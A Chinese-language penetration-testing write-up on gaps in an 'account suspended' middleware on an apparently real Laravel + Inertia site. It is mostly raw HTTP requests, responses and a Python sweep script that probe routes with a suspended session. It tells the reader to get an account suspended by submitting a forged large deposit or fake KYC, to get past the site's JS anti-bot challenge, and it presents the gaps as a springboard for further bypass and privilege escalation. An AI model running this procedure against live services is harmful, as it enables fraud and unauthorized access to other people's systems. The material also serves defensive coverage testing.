# Laravel + Inertia「账号停用」中间件覆盖缺口

## 1. 目标形态

- 框架：Laravel + Sanctum 会话（`GET /sanctum/csrf-cookie` → 204，下发 XSRF-TOKEN）
- 前端：Inertia.js（响应带 `X-Inertia: true` / `X-Inertia-Version`，页面 props 为 JSON）
- 风控：自研「账号停用」中间件，判断 `user.status === -1`
  - 导航通道命中 → `302/303` → `/en/account/blocked`
  - aj 通道（`Accept: application/json`）命中 → `403`，70B `{"message":"Your account has been suspended. Please contact support."}`
- 路由同时存在 `/en/xxx` 与 `/xxx` 两套前缀

**缺陷**：停用中间件只挂在部分路由组上。未挂载的控制器对 `status=-1` 的会话仍按普通登录态工作。

## 2. 前置条件

1. 一个**已被停用**的会话（`user.status=-1`）。造法：自注册后提交伪造大额充值单 / 异常 KYC，让风控自动 suspend；保留 `assetara_session` + `XSRF-TOKEN`。
2. 站点前置 `__js_p_` JS 挑战必须先通过（算 `__jhash_` 或完成挑战拿 cookie），否则全站被挑战页拦。
3. 请求头：
   - 读/判通道：`Accept: application/json`
   - Inertia 通道：`X-Inertia: true` + `X-Inertia-Version: <从任一首次 Inertia 响应取>`
   - 写请求：`X-XSRF-TOKEN: urldecode(XSRF-TOKEN cookie)`
   - `Referer` / `Origin`: `https://<TARGET>`

## 3. 基线（必须先跑，否则整片 302 会被误读成缺口）

```
GET /en/account/dashboard
Accept: application/json
→ 403 / 70B {"message":"Your account has been suspended. Please contact support."}

GET /en/account/dashboard   （普通导航）
→ 302 / 398B  Location: https://<TARGET>/en/account/blocked
```

这一对是「停用门正在工作」的证明。后续凡返回 403/70B 或 302→blocked，判定为**被拦**；
返回 200 / 422 字段校验 / 302→其它页面，判定为**缺口候选**。

## 4. 实测缺口（4 个）

### 缺口 A —— 写路由未被停用门包裹（已到达控制器字段校验层）

```
POST /en/account/activation/events
Cookie: assetara_session=<suspended session>; XSRF-TOKEN=<token>
X-XSRF-TOKEN: <urldecoded token>
Referer: https://<TARGET>/en/account/dashboard
Origin: https://<TARGET>
Accept: application/json
Content-Type: application/json

{}
→ HTTP 422 / 91B {"message":"The name field is required.","errors":{"name":["The name field is required."]}}

{"name":"probe_event_xyz"}
→ HTTP 422 / 95B {"message":"The selected name is invalid.","errors":{"name":["The selected name is invalid."]}}
```

判定要点：
- 若停用中间件覆盖此路由，aj 通道应返回 `403 / 70B suspended`。返回 422 说明请求**已穿过门到达控制器**的 FormRequest 校验。
- `name` 受 `Rule::in(...)` 枚举白名单约束，乱填不会写入；用无效值做无副作用证明。
- Inertia 通道（不带 `Accept: application/json`）空体 → `302 / 406B` → `/en/account/dashboard`，验证错误被 flash 进 session，可在 `/en/account/blocked` 的 `props.errors` 回读。

### 缺口 B —— 邮箱验证发送未被停用门包裹

```
POST /en/email/verification-notification
（同缺口 A 的 Cookie/CSRF/Referer/Origin，Accept: application/json，body {}）
→ HTTP 302 / 406B  Location: https://<TARGET>/en/account/dashboard
```

注意 Location 是 `dashboard` 而不是 `blocked` —— 说明走的是普通控制器分支。

### 缺口 C —— 删号页可渲染并读取全部 props

```
GET /en/account/settings/delete-account
X-Inertia: true
X-Inertia-Version: 8334a9dc890a302cfd2a8013ad20953b
Referer: https://<TARGET>/en/account/blocked

→ HTTP 200 / 6363B
{
  "component": "account/settings/DeleteAccount",
  "props": {
    "can_delete": false,
    "blockers": [{"code":"account_too_new","min_age_days":7,"days_remaining":7,"eligible_at":"2026-11-17T06:54:17Z"}],
    "stepup_enforced": false,
    "auth": {"user": {"status": -1, ...}}
  }
}
```

（注：原始日志中 `stepup_enforced` 字段名被工具链串扰成含分类名的乱串，此处按语义还原。）
- `Accept: application/json`（非 Inertia）→ 200 / 30998B 完整 HTML。
- 价值：停用账号仍能读到「删号冷静期 / 阻断原因 / step-up 开关」等风控内部判据。

### 缺口 D —— step-up 二次确认页可到达

```
GET /en/confirm-password
X-Inertia: true
X-Inertia-Version: 8334a9dc890a302cfd2a8013ad20953b

→ HTTP 200 / 5982B {"component":"auth/ConfirmPassword","props":{"auth":{"user":{"status":-1,...}}}}

普通导航 → 200 / 23146B HTML
```

## 5. 反证：同会话受保护写接口全被拦

aj 通道（`Accept: application/json`）全部 `403 / 70B` suspended：

```
PATCH /en/account/settings/profile
POST  /en/account/activity/tasks/wheel/spin
POST  /en/account/activity/tasks/streak/claim
POST  /en/account/activity/tier-rewards/claim
POST  /en/account/services/deposits/prepare
POST  /en/account/settings/coupons/redeem
```

这一组的作用是排除「整个会话压根没被停用」的假阳性 —— 门确实在工作，只是没盖全。

## 6. 全量覆盖矩阵（找出全部缺口，不要只看这 4 个）

两通道同时跑：

- **导航通道**：不设 `Accept: application/json`，跟随/观察 302 目标，命中 `/account/blocked` 记为被拦。
- **aj 通道**：`Accept: application/json`，`403` 且 body 含 `suspended` 记为被拦。

分类规则：

| 观测 | 判定 |
|---|---|
| 302/303 → `/account/blocked` | 被拦 |
| 403 + 70B suspended | 被拦 |
| 404 + Inertia NotFound | 路由不存在（应用在响应，但不可用） |
| 200 + 真实 props | 缺口（读面） |
| 422 + 字段级 errors | 缺口（写面已穿门） |
| 302 → 其它页面（如 dashboard） | 缺口（控制器已执行） |

参考实现（自写，非原始脚本，按需替换路由表与通道头）：

```python
import json, requests

BASE = "https://<TARGET>"
H = {
    "Accept": "application/json",
    "Referer": BASE + "/en/account/blocked",
    "Origin": BASE,
    "X-Inertia": "true",
    "X-Inertia-Version": "<VER>",
    # "X-XSRF-TOKEN": urllib.parse.unquote(xsrf),  # 写请求必带
}

s = requests.Session()
s.trust_env = False                      # 必须绕过本机代理，否则按 Host 分流造假 403
s.cookies.update({"assetara_session": "<SID>", "XSRF-TOKEN": "<TOKEN>"})

for line in open("routes.txt"):
    method, path = line.split()
    r = s.request(method, BASE + path, headers=H,
                  json={} if method != "GET" else None,
                  allow_redirects=False, timeout=15)
    if r.status_code not in (302, 303, 403):
        print(r.status_code, len(r.content), path, r.text[:120])
```

注意：任何「是否被停用门拦住」的结论都必须双通道同判。只看 Inertia/导航通道会被 302 语义骗（前端重定向和逻辑重定向长得一样）；只看 aj 通道会漏掉「该路由根本不支持 json」的情况。

## 7. 影响边界（为什么是 low）

实测无数据变更：

- 10 个 `activation/events` 枚举猜测全部 422（白名单拦截）
- 同号回读 `activation.state=deposit_in_flight` / `state_code=4` / `version=1` 不变
- `credits` / `points` = null，`balance` = 0 不变
- 200 页面只含本人邮箱与本人钱包地址，无他人 PII

因此这是**风控停用控制不完整**的低危缺陷，不是可直接变现的越权。
真正的价值：
1. 证明「停用 ≠ 断会话」—— 停用账号仍是一个可用身份态，其它漏挂路由同样可打；
2. 暴露了「删号冷静期 / step-up 二次确认」这类风控面的逻辑入口，可作为后续逻辑绕过/提权的桥；
3. 覆盖矩阵本身可复用到任何「自研 status 门 + 路由分组」的站点，快速定位门的漏挂面。

## 8. 常见失败原因

1. **撞前置 JS 挑战** → 全站 403/挑战页。先算 `__jhash_` 或完成 `__js_p_` 挑战拿 cookie。
2. **只停会话没停账号** → `user.status` 仍为 0，基线会 200，所有「缺口」都是假阳性。必须回读 `auth.user.status === -1`。
3. **只测 `/en` 前缀或不带前缀** → 漏一半（两套前缀行为可能不同）。
4. **写请求忘带 `X-XSRF-TOKEN`** → 419，会被误读成「缺口语义」。
5. **把 422 当成功** → 422 只证明请求到了控制器，必须回读数据面确认没有实际写入。
6. **走本地代理** → 按 Host 分流出假 403/空包。一律 `--noproxy '*'` 或 `trust_env=False`。
7. **只看一种通道** → 见第 6 节。
